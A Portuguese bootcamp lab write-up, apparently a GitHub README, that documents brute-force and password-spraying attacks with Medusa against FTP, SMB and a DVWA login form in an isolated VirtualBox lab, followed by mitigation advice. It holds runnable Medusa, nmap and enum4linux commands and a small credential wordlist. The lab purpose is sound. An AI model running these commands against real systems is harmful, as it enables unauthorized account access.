# Ataques de Força Bruta com Medusa em Ambiente Controlado (Kali Linux + Metasploitable 2 + DVWA)

## 📌 Objetivo

Este projeto foi desenvolvido como desafio prático do bootcamp da **DIO**, com o objetivo de simular, documentar e analisar ataques de força bruta contra serviços de rede e aplicações web em um **ambiente de laboratório isolado**, utilizando o **Kali Linux** e a ferramenta **Medusa**. O foco é educacional: compreender como esses ataques funcionam, como detectá-los e, principalmente, como mitigá-los.

> ⚠️ **Aviso legal:** todos os testes foram realizados exclusivamente em máquinas virtuais de propósito didático (Metasploitable 2 e DVWA), isoladas em uma rede interna *host-only* do VirtualBox, sem qualquer acesso à internet ou a sistemas de terceiros. Realizar ataques de força bruta contra sistemas sem autorização é crime previsto na Lei nº 12.737/2012 (Lei Carolina Dieckmann) e no Marco Civil da Internet.

---

## 🧱 1. Ambiente de Laboratório

### 1.1 Topologia

| Máquina | Função | IP (exemplo) |
|---|---|---|
| Kali Linux | Máquina atacante | 192.168.56.10 |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB, DVWA) | 192.168.56.20 |

### 1.2 Configuração da rede

1. No VirtualBox, criar uma **rede somente-host (Host-Only Adapter)** em *Arquivo > Gerenciador de Rede Host*.
2. Configurar as duas VMs (Kali e Metasploitable 2) com um adaptador de rede nesse modo, garantindo que fiquem na mesma sub-rede e isoladas da rede física/internet.
3. Validar a conectividade com `ping` entre as duas máquinas.

```bash
# No Kali, verificar o próprio IP
ip a

# Testar conectividade com o alvo
ping -c 4 192.168.56.20
```

### 1.3 Reconhecimento inicial (Nmap)

Antes de qualquer tentativa de força bruta, mapear os serviços expostos no alvo:

```bash
nmap -sV -p- 192.168.56.20
```

Serviços relevantes identificados:
- **21/tcp** – FTP (vsftpd)
- **139,445/tcp** – SMB (Samba)
- **80/tcp** – HTTP (hospedando o DVWA)

---

## 📁 2. Wordlists Utilizadas

Para manter o exercício simples e reprodutível, criar wordlists pequenas e customizadas em vez de usar listas gigantes como `rockyou.txt`.

**`users.txt`**
```
admin
msfadmin
user
root
guest
```

**`passwords.txt`**
```
123456
password
msfadmin
admin123
toor
letmein
```

> As credenciais `msfadmin:msfadmin` são as credenciais padrão conhecidas do Metasploitable 2, incluídas de propósito para demonstrar o sucesso do ataque.

---

## 🎯 3. Cenário 1 — Força Bruta em FTP

### Comando utilizado

```bash
medusa -h 192.168.56.20 -U users.txt -P passwords.txt -M ftp
```

Parâmetros:
- `-h` → host alvo
- `-U` → lista de usuários
- `-P` → lista de senhas
- `-M ftp` → módulo do protocolo FTP

### Resultado

O Medusa testa as combinações de usuário/senha e reporta sucesso para a credencial `msfadmin:msfadmin`, exibindo uma linha do tipo:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validar o acesso

```bash
ftp 192.168.56.20
# login: msfadmin / senha: msfadmin
```
Login bem-sucedido, confirmando a vulnerabilidade.

---

## 🌐 4. Cenário 2 — Automação de Tentativas no DVWA (Formulário Web)

O DVWA (nível de segurança "low") possui um formulário de login vulnerável a força bruta, sem *rate limiting* nem captcha.

### Passo 1 — Capturar a requisição

Usando o navegador (F12/DevTools) ou o Burp Suite, identificar a requisição POST de login para extrair:
- Campos do formulário (`username`, `password`, `Login`)
- O cookie de sessão (`PHPSESSID`) e o token CSRF (`user_token`), exigidos pelo DVWA

### Passo 2 — Ataque com Medusa (módulo web-form)

```bash
medusa -h 192.168.56.20 -U users.txt -P passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY_SIGNAL:"login failed" \
  -m FORM-METHOD:"POST"
```

> Na prática, por causa do token CSRF, muitas vezes é necessário usar um script auxiliar (Python com `requests`/`BeautifulSoup`) para renovar o token a cada tentativa, ou desabilitar temporariamente a proteção CSRF no próprio DVWA para fins didáticos.

### Resultado esperado

O Medusa reporta qual combinação de usuário/senha retornou uma resposta diferente da mensagem de "login failed", indicando sucesso de autenticação.

---

## 🖥️ 5. Cenário 3 — Password Spraying em SMB com Enumeração de Usuários

Diferente do brute force tradicional (muitas senhas por usuário), o **password spraying** testa **poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta.

### Passo 1 — Enumeração de usuários via SMB

```bash
enum4linux -U 192.168.56.20
```
ou

```bash
smbclient -L //192.168.56.20 -N
```

Essa etapa lista os usuários válidos do sistema, que vão alimentar a wordlist `users.txt`.

### Passo 2 — Password spraying com Medusa

```bash
medusa -h 192.168.56.20 -U users.txt -p "123456" -M smbnt
```

Aqui usar `-p` (senha única) em vez de `-P` (lista de senhas), testando a mesma senha contra todos os usuários enumerados — a essência do *spraying*.

### Resultado

Contas com senhas fracas e repetidas são identificadas rapidamente, demonstrando o risco de políticas de senha inconsistentes entre usuários.

---

## 🛡️ 6. Recomendações de Mitigação

| Vulnerabilidade explorada | Recomendação |
|---|---|
| Senhas fracas/padrão (FTP, SMB) | Política de senha forte, troca de credenciais padrão, MFA onde possível |
| Login web sem limite de tentativas (DVWA) | Implementar *rate limiting*, CAPTCHA, bloqueio temporário após N tentativas |
| Enumeração de usuários via SMB | Restringir sessões nulas/anônimas (`restrict anonymous`), desabilitar compartilhamentos desnecessários |
| Ausência de monitoramento | Configurar alertas de SIEM/IDS para múltiplas tentativas de login falhas |
| Protocolos em texto claro (FTP) | Substituir por SFTP/FTPS |
| Falta de segmentação de rede | Isolar serviços críticos em VLANs/segmentos protegidos |

---

## 📚 7. Aprendizados

- Ataques de força bruta são simples de executar, mas sua eficácia depende diretamente da qualidade das senhas e da ausência de controles de limitação de tentativas.
- O **password spraying** é mais furtivo que o brute force tradicional, pois evita bloqueios de conta por tentativas excessivas em um único usuário.
- Ferramentas de automação (Medusa) tornam viável testar centenas de combinações em segundos, reforçando a importância de MFA e políticas de senha robustas.
- Testes em ambiente controlado (VMs isoladas) são essenciais para praticar essas técnicas de forma ética e segura.

---

## 🔧 Ferramentas Utilizadas

- [Kali Linux](https://www.kali.org/)
- [Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap](https://nmap.org/book/)
- Metasploitable 2
- DVWA (Damn Vulnerable Web Application)
- VirtualBox (rede host-only)